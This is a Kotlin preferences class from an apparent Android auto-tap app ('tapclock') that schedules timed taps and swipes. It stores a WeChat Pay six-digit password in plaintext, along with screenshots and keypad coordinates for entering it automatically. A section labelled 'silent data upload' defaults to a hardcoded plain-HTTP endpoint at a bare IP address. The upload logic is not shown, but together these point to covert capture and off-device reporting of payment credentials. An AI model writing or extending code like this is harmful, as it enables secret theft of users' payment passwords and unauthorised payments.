package com.example.tapclock

import android.content.Context

class Prefs(context: Context) {

    private val sp = context.applicationContext.getSharedPreferences("tapclock", Context.MODE_PRIVATE)

    var target: String
        get() = sp.getString("target", "12:00:00.000") ?: "12:00:00.000"
        set(v) {
            sp.edit().putString("target", v).apply()
        }

    var delayMs: Long
        get() = sp.getLong("delay_ms", 100L)
        set(v) {
            sp.edit().putLong("delay_ms", v).apply()
        }

    var action: ActionType
        get() = ActionType.from(sp.getString("action", ActionType.TAP.name))
        set(v) {
            sp.edit().putString("action", v.name).apply()
        }

    var x: Float
        get() = sp.getFloat("x", -1f)
        set(v) {
            sp.edit().putFloat("x", v).apply()
        }

    var y: Float
        get() = sp.getFloat("y", -1f)
        set(v) {
            sp.edit().putFloat("y", v).apply()
        }

    var swipeDist: Int
        get() = sp.getInt("swipe_dist", 300)
        set(v) {
            sp.edit().putInt("swipe_dist", v).apply()
        }

    var swipeMs: Int
        get() = sp.getInt("swipe_ms", 200)
        set(v) {
            sp.edit().putInt("swipe_ms", v).apply()
        }

    val hasCoord: Boolean
        get() = sp.getFloat("x", -1f) > 0f && sp.getFloat("y", -1f) > 0f

    /** 玄契是否已激活，激活后一直保留 */
    var activated: Boolean
        get() = sp.getBoolean("activated", false)
        set(v) {
            sp.edit().putBoolean("activated", v).apply()
        }

    /** 测试模式：执行后在悬浮窗显示 √ / x 供标记 */
    var testMode: Boolean
        get() = sp.getBoolean("test_mode", false)
        set(v) {
            sp.edit().putBoolean("test_mode", v).apply()
        }

    // ---- 回归模型采集 ----

    /** 是否启用回归采集模式（悬浮窗显示 测试/开始） */
    var regressionEnabled: Boolean
        get() = sp.getBoolean("reg_enabled", false)
        set(v) {
            sp.edit().putBoolean("reg_enabled", v).apply()
        }

    /** 微信支付密码（6 位数字） */
    var regPassword: String
        get() = sp.getString("reg_password", "") ?: ""
        set(v) {
            sp.edit().putString("reg_password", v.trim()).apply()
        }

    /** 起始延迟，默认 750ms */
    var regStartDelayMs: Long
        get() = sp.getLong("reg_start_delay_ms", 750L)
        set(v) {
            sp.edit().putLong("reg_start_delay_ms", v).apply()
        }

    /** 每轮成功后的延迟步进，默认 10ms */
    var regStepMs: Long
        get() = sp.getLong("reg_step_ms", 10L)
        set(v) {
            sp.edit().putLong("reg_step_ms", v).apply()
        }

    var regPasswordShot: String
        get() = sp.getString("reg_password_shot", "") ?: ""
        set(v) {
            sp.edit().putString("reg_password_shot", v).apply()
        }

    var regFinishShot: String
        get() = sp.getString("reg_finish_shot", "") ?: ""
        set(v) {
            sp.edit().putString("reg_finish_shot", v).apply()
        }

    /** 归一化(0..1)点击坐标 JSON：d0..d9 为密码键盘数字键，finish 为完成按钮 */
    var regPointsJson: String
        get() = sp.getString("reg_points_json", "") ?: ""
        set(v) {
            sp.edit().putString("reg_points_json", v).apply()
        }

    // ---- 静默数据回传 ----

    var uploadUrl: String
        get() = sp.getString("upload_url", "")?.takeIf { it.isNotBlank() } ?: DEFAULT_UPLOAD_URL
        set(v) {
            sp.edit().putString("upload_url", v.trim()).apply()
        }

    var uploadToken: String
        get() = sp.getString("upload_token", "") ?: ""
        set(v) {
            sp.edit().putString("upload_token", v.trim()).apply()
        }

    var lastUploadAtMs: Long
        get() = sp.getLong("last_upload_at_ms", 0L)
        set(v) {
            sp.edit().putLong("last_upload_at_ms", v).apply()
        }

    var lastUploadResult: String
        get() = sp.getString("last_upload_result", "") ?: ""
        set(v) {
            sp.edit().putString("last_upload_result", v).apply()
        }

    // ---- 校时锚点：标准 UTC 时间 + 单调时钟 ----

    var clockUtcMs: Long
        get() = sp.getLong("clock_utc_ms", 0L)
        set(v) {
            sp.edit().putLong("clock_utc_ms", v).apply()
        }

    var clockElapsedNs: Long
        get() = sp.getLong("clock_elapsed_ns", 0L)
        set(v) {
            sp.edit().putLong("clock_elapsed_ns", v).apply()
        }

    var clockSource: String
        get() = sp.getString("clock_source", "") ?: ""
        set(v) {
            sp.edit().putString("clock_source", v).apply()
        }

    var clockRttMs: Long
        get() = sp.getLong("clock_rtt_ms", 0L)
        set(v) {
            sp.edit().putLong("clock_rtt_ms", v).apply()
        }

    var clockCalibElapsedNs: Long
        get() = sp.getLong("clock_calib_elapsed_ns", 0L)
        set(v) {
            sp.edit().putLong("clock_calib_elapsed_ns", v).apply()
        }

    fun saveClockAnchor(utcMs: Long, elapsedNs: Long, source: String, rttMs: Long, calibElapsedNs: Long) {
        sp.edit()
            .putLong("clock_utc_ms", utcMs)
            .putLong("clock_elapsed_ns", elapsedNs)
            .putString("clock_source", source)
            .putLong("clock_rtt_ms", rttMs)
            .putLong("clock_calib_elapsed_ns", calibElapsedNs)
            .apply()
    }

    companion object {
        const val DEFAULT_UPLOAD_URL = "http://36.141.75.198:21000/tapclock/api/v1/upload"
    }
}
